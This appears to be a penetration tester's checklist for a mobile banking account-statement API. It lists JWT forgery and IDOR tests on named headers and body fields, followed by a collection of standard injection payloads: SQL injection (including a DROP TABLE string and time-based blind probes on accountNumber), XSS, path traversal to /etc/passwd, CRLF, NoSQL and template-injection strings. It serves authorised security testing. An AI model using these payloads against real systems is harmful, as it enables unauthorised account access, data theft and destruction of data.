# MASTG
## Parameter Test Cases — Account Statement Module

### Headers

- [ ] `deviceid` / `deviceUuid` / `wlDeviceId` — swap to another valid device ID, reuse same JWT, check device-binding enforcement
- [ ] `deviceid` / `deviceUuid` / `wlDeviceId` — send malformed/empty value
- [ ] `deviceid` / `deviceUuid` / `wlDeviceId` — reuse same device ID across two different user sessions
- [ ] `authorization` (JWT) — tamper `sub` claim, replay
- [ ] `authorization` (JWT) — tamper `CAM_USER_ID` / `CAM_MOBILE_NO` claims
- [ ] `authorization` (JWT) — tamper `resource_access.roles` for privilege escalation
- [ ] `authorization` (JWT) — re-sign with `alg: none`
- [ ] `authorization` (JWT) — re-sign with weak/guessed HMAC key (RS256→HS256 confusion)
- [ ] `authorization` (JWT) — replay after `exp` has passed
- [ ] `authorization` — strip header entirely, check response
- [ ] `txnid` — replay same value twice (idempotency check)
- [ ] `txnid` — send predictable/sequential values, check for logic tied to it
- [ ] `usertype` — change `ETB` to other values (e.g. `NTB`), check path/authz change
- [ ] `x-apikey` — remove header
- [ ] `x-apikey` — truncate/modify key
- [ ] `x-apikey` — reuse expired/revoked key
- [ ] `orgid` — swap to another valid org string (cross-tenant IDOR)
- [ ] `ft42isg` — toggle `Y`/`N`, check if integrity check is skipped
- [ ] `currenttimestamp` — send future timestamp
- [ ] `currenttimestamp` — send past/expired timestamp (replay window check)
- [ ] `platform` — change `flutter` to `android`/`ios`/`web`, check behavior diff

### Body Parameters

- [ ] `accountNumber` — swap to another account not owned by authenticated user (core IDOR)
- [ ] `accountNumber` — leading zeros stripped/added
- [ ] `accountNumber` — non-numeric value
- [ ] `accType` — change `SBA` to other account type codes, check scope change
- [ ] `corpID` / `corpId` — swap to a different corporate entity ID (cross-corp IDOR)
- [ ] `userID` / `userId` — swap to another valid user, same corp
- [ ] `userID` / `userId` — swap to another valid user, different corp
- [ ] `sessionID` — reuse from a different device/IP
- [ ] `sessionID` — malformed format
- [ ] `tokenID` — replay from different client IP
- [ ] `tokenID` — tamper single character, check validation strictness
- [ ] `mpinRefNr` — populate `"NA"` field with real/random/injected value
- [ ] `deviceBindRefNr` — populate `"NA"` field with arbitrary/injected value
- [ ] `biocatchUuid` — remove entirely
- [ ] `biocatchUuid` — tamper value
- [ ] `biocatchUuid` — reuse from a different session
- [ ] `deviceToken` — tamper/strip, check error handling
- [ ] `sha256Enabled` — flip `Y` → `N`, check if integrity check is bypassed
- [ ] `hsId` — tamper hash, confirm request is rejected
- [ ] `clientip` / `clientipv6` — spoof to different IP than real TCP source
- [ ] `mobileNumber` — swap to another valid number, check correlation checks
- [ ] `emailID` — tamper value, check identity-tie validation
- [ ] `deviceId` / `deviceVersion` / `devicePlatform` — spoof unrealistic combos

SQL INJECTION
'
''
'--
' OR '1'='1
' OR 1=1--
admin'--
' UNION SELECT NULL--
' UNION SELECT NULL,NULL,NULL--
1' AND SLEEP(5)--
'; WAITFOR DELAY '0:0:5'--
' OR SLEEP(5)--
'||pg_sleep(5)--
1 OR 1=1
1; DROP TABLE users--
' AND 1=CONVERT(int,(SELECT @@version))--

XSS IF Webview  or its enabe hybird render
XSS Payloads (agar koi WebView/hybrid screen render karta hai)
<script>alert(1)</script>
<img src=x onerror=alert(1)>
"><script>alert(1)</script>
javascript:alert(1)
<svg onload=alert(1)>
';alert(1);//

  Command injection
  ../../../etc/passwd
..\..\..\windows\win.ini
%2e%2e%2f%2e%2e%2f
....//....//etc/passwd
/etc/passwd%00

%00  (null byte)
%0d%0a  (CRLF injection)
<>
&
"
'
\
%27
%22

Boundary Type confusion
-1
0
999999999999999999
abc (where number expected)
1.5 (where integer expected)
true/false (where string are expected )
empty string ""
null
very long string (10000+ characters)

NoSQL Injection (If MongoDB type backend are there)
{"$ne": null}
{"$gt": ""}
{"$regex": ".*"}

Unicode / Encoding Bypass
%2527 (double encoding)
＜script＞ (fullwidth unicode)
\u0027 (unicode escape)

Format String
%s%s%s%s
%n%n%n%n
{{7*7}} (SSTI test)
${7*7} (SSTI test)

Business logic specific ( account statement module )
accountNumber: non-numeric, leading zeros, negative, another user ka
mobileNumber: invalid format, country code tamper
amount fields: negative, decimal overflow, zero
Test 2 — Boolean-based blind:
json
{ "accountNumber": "000012345678' OR '1'='1" }
{ "accountNumber": "000012345678' AND '1'='2" }
Test 3 — Time-based blind (confirms injection without needing visible output):

json
{ "accountNumber": "000012345678' OR SLEEP(5)--" }
{ "accountNumber": "000012345678'; WAITFOR DELAY '0:0:5'--" }
